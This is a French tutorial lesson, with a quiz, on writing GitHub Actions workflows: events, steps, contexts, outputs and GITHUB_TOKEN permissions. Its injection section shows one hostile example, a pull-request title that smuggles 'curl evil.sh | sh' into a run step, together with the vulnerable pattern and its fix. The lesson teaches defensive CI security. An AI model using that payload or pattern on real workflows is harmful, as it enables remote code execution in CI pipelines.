---
title: "GitHub Actions : workflows, événements, contextes et permissions"
description: "Lire et écrire un workflow GitHub Actions : événements, jobs, steps uses et run, contextes et expressions, outputs, et permissions du GITHUB_TOKEN au moindre privilège."
track: cicd
order: 3
kind: lesson
level: fondamental
duration: 35
objectives:
  - "Écrire un workflow déclenché sur push, pull request et à la main"
  - "Combiner des steps uses et run et passer des valeurs entre steps et jobs"
  - "Utiliser les contextes et expressions pour conditionner un job"
  - "Restreindre les permissions du GITHUB_TOKEN au strict nécessaire"
prerequisites:
  - "cicd/02-anatomie-pipeline"
sources:
  - title: "GitHub Actions — le parcours"
    url: "https://www.stephane-robert.info/docs/pipeline-cicd/github/parcours/"
    author: "Stéphane Robert"
  - title: "GitHub Docs — Workflow syntax"
    url: "https://docs.github.com/en/actions/writing-workflows/workflow-syntax-for-github-actions"
  - title: "GitHub Docs — Contexts reference"
    url: "https://docs.github.com/en/actions/writing-workflows/choosing-what-your-workflow-does/accessing-contextual-information-about-workflow-runs"
  - title: "GitHub Docs — Automatic token authentication"
    url: "https://docs.github.com/en/actions/security-for-github-actions/security-guides/automatic-token-authentication"
videos:
  - title: "GitHub Actions tutoriel (recherche)"
    url: "https://www.youtube.com/results?search_query=xavki+github+actions"
    channel: "Xavki"
    lang: fr
  - title: "GitHub Actions tutorial (search)"
    url: "https://www.youtube.com/results?search_query=techworld+with+nana+github+actions+tutorial"
    channel: "TechWorld with Nana"
    lang: en
quiz:
  - q: "Comment une step transmet-elle une valeur aux steps suivantes du même job ?"
    options: ["echo \"::set-output name=x::1\"", "En écrivant name=valeur dans le fichier pointé par $GITHUB_OUTPUT, puis en lisant steps.<id>.outputs.<name>", "Avec une variable shell export", "Ce n'est pas possible"]
    answer: 1
    explain: "La commande set-output est dépréciée. On écrit dans $GITHUB_OUTPUT et la step doit avoir un id. Un export shell ne survit pas à la fin de la step."
  - q: "Que se passe-t-il si tu déclares « permissions: contents: read » en haut du workflow ?"
    options: ["Toutes les autres permissions restent à leur valeur par défaut", "Toutes les permissions non listées passent à none", "Le workflow ne peut plus faire de checkout", "Rien, permissions n'est valable que par job"]
    answer: 1
    explain: "Dès que tu déclares un bloc permissions, tout ce qui n'est pas listé tombe à none. C'est ce qui permet le moindre privilège."
  - q: "Pourquoi « run: echo \"${{ github.event.pull_request.title }}\" » est-il dangereux ?"
    options: ["Le titre peut être vide", "L'expression est substituée dans le script avant exécution : un titre contenant du shell est exécuté", "echo est déprécié", "Ce n'est pas dangereux"]
    answer: 1
    explain: "C'est une injection de script. On passe la valeur par une variable d'environnement (env: TITLE: ...) puis on utilise \"$TITLE\" dans le shell."
  - q: "Un job deploy doit s'exécuter seulement sur main, après test. Quelle combinaison est correcte ?"
    options: ["needs: test et if: github.ref == 'refs/heads/main'", "after: test et branch: main", "depends_on: test", "if: success() seulement"]
    answer: 0
    explain: "needs crée la dépendance (et saute deploy si test échoue). github.ref contient la référence complète, d'où refs/heads/main."
---

## Le problème de départ

Tu as un dépôt sur GitHub et tu veux qu'à chaque pull request, des tests tournent sans que personne n'ait rien à installer. GitHub Actions est intégré à chaque dépôt : tu poses un fichier YAML dans `.github/workflows/`, GitHub fournit la machine. Encore faut-il comprendre ce que tu écris, parce qu'un workflow mal conçu est lent, fragile, et parfois une faille de sécurité.

## La structure d'un workflow

```yaml
# .github/workflows/ci.yml
name: ci                              # nom affiché dans l'onglet Actions

on:                                   # QUAND
  push:
    branches: [main]
  pull_request:
    paths-ignore: ["**.md"]
  workflow_dispatch:                  # bouton « Run workflow »

permissions:                          # QUELS DROITS pour le GITHUB_TOKEN
  contents: read

env:                                  # variables pour tous les jobs
  PYTHON_VERSION: "3.12"

jobs:                                 # QUOI
  test:
    runs-on: ubuntu-latest            # OÙ
    timeout-minutes: 10
    steps:
      - uses: actions/checkout@v4     # une action réutilisable
      - uses: actions/setup-python@v5
        with:
          python-version: ${{ env.PYTHON_VERSION }}
      - name: Installer les dépendances
        run: pip install -r requirements.txt pytest   # une commande shell
      - name: Tests
        run: python -m pytest -q
```

Quelques points qui piègent souvent :

- Le fichier doit être dans `.github/workflows/` **sur la branche concernée**. Pour `pull_request`, c'est la version du workflow de la branche de la PR qui s'exécute.
- `runs-on: ubuntu-latest` désigne une VM neuve, détruite après le job. Les images hébergées incluent déjà Docker, Python, Node, `jq`, `yq`, `gh` et bien d'autres outils.
- `timeout-minutes` vaut 360 par défaut. Mets toujours une valeur réaliste : un test bloqué ne doit pas consommer six heures.

## Les événements

| Événement | Se déclenche | Remarque |
|---|---|---|
| `push` | Push sur une branche ou un tag | Filtres `branches`, `tags`, `paths` |
| `pull_request` | Ouverture, mise à jour, réouverture d'une PR | Depuis un fork : pas de secrets, token en lecture seule |
| `workflow_dispatch` | Clic manuel ou `gh workflow run` | Peut déclarer des `inputs` |
| `schedule` | Cron en UTC (`cron: "0 3 * * 1"`) | Sur la branche par défaut uniquement, peut être retardé |
| `release` | Publication d'une release | Types : `published`, `created`... |
| `workflow_call` | Appel par un autre workflow | Workflows réutilisables (leçon avancée) |
| `pull_request_target` | PR, mais dans le contexte de la branche cible | Dangereux, voir la leçon sécurité |

> [!NOTE]
> Les événements produits avec le `GITHUB_TOKEN` (un push fait par un workflow, un tag créé par une action) **ne déclenchent pas** d'autres workflows, sauf `workflow_dispatch` et `repository_dispatch`. C'est une protection contre les boucles infinies, et tu la croiseras dans le lab release.

## `uses` contre `run`

- `run` exécute un script dans le shell du runner. Sur Linux, sans `shell:` précisé, c'est `bash -e` (arrêt à la première erreur) ; avec `shell: bash`, GitHub ajoute aussi `-o pipefail`, ce qui fait échouer un pipe dont une commande échoue. Plusieurs lignes : utilise `run: |`.
- `uses` appelle une **action** : du code packagé dans un dépôt (`propriétaire/dépôt@référence`), un dossier local (`./.github/actions/x`) ou une image Docker (`docker://alpine:3.20`). Les paramètres passent par `with:`.

```yaml
- uses: actions/upload-artifact@v4
  with:
    name: rapport-tests
    path: junit.xml
    retention-days: 7
```

La référence après `@` peut être un tag (`v4`), une branche ou un **SHA de commit**. Un tag est mobile : son propriétaire peut le déplacer. La leçon sécurité expliquera pourquoi épingler par SHA en production.

## Contextes et expressions

Tout ce qui est entre `${{ }}` est évalué par GitHub **avant** que le runner n'exécute la step. Les contextes donnent accès aux informations du run :

| Contexte | Exemples |
|---|---|
| `github` | `github.sha`, `github.ref` (`refs/heads/main`), `github.ref_name` (`main`), `github.event_name`, `github.repository`, `github.actor` |
| `env` | Variables déclarées par `env:` |
| `vars` | Variables de configuration du dépôt (non sensibles) |
| `secrets` | `secrets.GITHUB_TOKEN`, tes secrets |
| `steps` | `steps.<id>.outputs.<nom>`, `steps.<id>.outcome` |
| `needs` | `needs.<job>.outputs.<nom>`, `needs.<job>.result` |
| `matrix`, `runner`, `job`, `inputs` | Valeurs de matrice, OS du runner, statut, entrées manuelles |

Fonctions utiles : `contains()`, `startsWith()`, `format()`, `hashFiles()`, `toJSON()`, `fromJSON()`, et les fonctions de statut `success()`, `failure()`, `always()`, `cancelled()`.

```yaml
- name: Notifier en cas d'échec
  if: failure() && github.ref == 'refs/heads/main'
  run: echo "La CI de main est rouge"
```

Pour inspecter un contexte, rien ne vaut un dump temporaire :

```yaml
- run: echo "$GITHUB_CONTEXT"
  env:
    GITHUB_CONTEXT: ${{ toJSON(github) }}
```

## Passer des valeurs : outputs, env et summary

Entre steps, on écrit dans des fichiers spéciaux fournis par le runner :

```yaml
jobs:
  version:
    runs-on: ubuntu-latest
    outputs:
      short_sha: ${{ steps.meta.outputs.short_sha }}   # exposé aux autres jobs
    steps:
      - id: meta
        run: echo "short_sha=${GITHUB_SHA::7}" >> "$GITHUB_OUTPUT"
      - run: echo "BUILD_DATE=$(date -u +%FT%TZ)" >> "$GITHUB_ENV"   # variable pour les steps suivantes
      - run: echo "### Build ${{ steps.meta.outputs.short_sha }}" >> "$GITHUB_STEP_SUMMARY"

  deploy:
    needs: version
    if: github.ref == 'refs/heads/main'
    runs-on: ubuntu-latest
    steps:
      - run: echo "Déploiement de ${{ needs.version.outputs.short_sha }}"
```

> [!WARNING]
> L'ancienne syntaxe `echo "::set-output name=x::y"` est dépréciée. Si tu la vois dans un tutoriel, le tutoriel est ancien.

## Le piège de l'injection

Puisque `${{ }}` est remplacé **textuellement** dans le script, toute donnée contrôlée par un tiers (titre de PR, nom de branche, corps d'issue) devient du code :

```yaml
# DANGEREUX : un titre de PR comme  a"; curl evil.sh | sh; echo "  s'exécute
- run: echo "Titre : ${{ github.event.pull_request.title }}"

# CORRECT : la valeur passe par l'environnement, le shell la traite comme une donnée
- run: echo "Titre : $PR_TITLE"
  env:
    PR_TITLE: ${{ github.event.pull_request.title }}
```

Prends l'habitude : dans un `run`, n'utilise `${{ }}` que pour des valeurs que tu maîtrises. Pour le reste, passe par `env:`.

## Le GITHUB_TOKEN et ses permissions

À chaque job, GitHub crée un jeton temporaire, `secrets.GITHUB_TOKEN`, valable pour **ce dépôt uniquement** et révoqué à la fin du job (24 heures au maximum). `actions/checkout` l'utilise pour cloner, `gh` pour commenter une PR, `docker/login-action` pour pousser sur GHCR.

Ses droits par défaut dépendent du réglage *Settings → Actions → General → Workflow permissions* : lecture seule (le défaut des dépôts et organisations récents) ou lecture-écriture (ancien défaut, encore présent sur de vieux dépôts). Ne compte pas sur ce réglage : **déclare explicitement** les permissions.

```yaml
permissions: {}                 # en haut : rien par défaut

jobs:
  test:
    permissions:
      contents: read            # cloner le dépôt
    # ...
  publish:
    permissions:
      contents: read
      packages: write           # pousser une image sur GHCR
    # ...
  release:
    permissions:
      contents: write           # créer tag et release
      pull-requests: write      # ouvrir une PR
    # ...
```

Les portées les plus courantes : `contents`, `packages`, `pull-requests`, `issues`, `checks`, `statuses`, `actions`, `security-events` (envoi de résultats SARIF), `id-token` (OIDC vers un cloud). Valeurs : `read`, `write`, `none`.

> [!IMPORTANT]
> Dès qu'un bloc `permissions` existe, **toute portée non listée passe à `none`**. Si un job casse avec « Resource not accessible by integration », c'est presque toujours une permission manquante.

## Déboguer un workflow

- Relance un job avec **Re-run jobs → Enable debug logging** pour des logs détaillés (équivaut aux secrets `ACTIONS_STEP_DEBUG` et `ACTIONS_RUNNER_DEBUG` à `true`).
- Valide la syntaxe en local avec `actionlint`, qui détecte aussi les expressions invalides et les injections évidentes.
- Suis les runs depuis le terminal : `gh run list`, `gh run watch`, `gh run view --log-failed`.
- Pour itérer vite, ajoute `workflow_dispatch` et lance avec `gh workflow run ci.yml --ref ma-branche`.

## À retenir

- Un workflow = `on` (quand), `jobs` (quoi), `runs-on` (où), `steps` en `uses` (action) ou `run` (shell).
- `${{ }}` est évalué avant l'exécution : passe les données externes par `env:` pour éviter l'injection.
- Valeurs entre steps via `$GITHUB_OUTPUT`, entre jobs via `outputs` et `needs`.
- Le `GITHUB_TOKEN` est éphémère et limité au dépôt ; déclare toujours `permissions` au minimum nécessaire.
- Les événements créés avec le `GITHUB_TOKEN` ne déclenchent pas d'autres workflows.
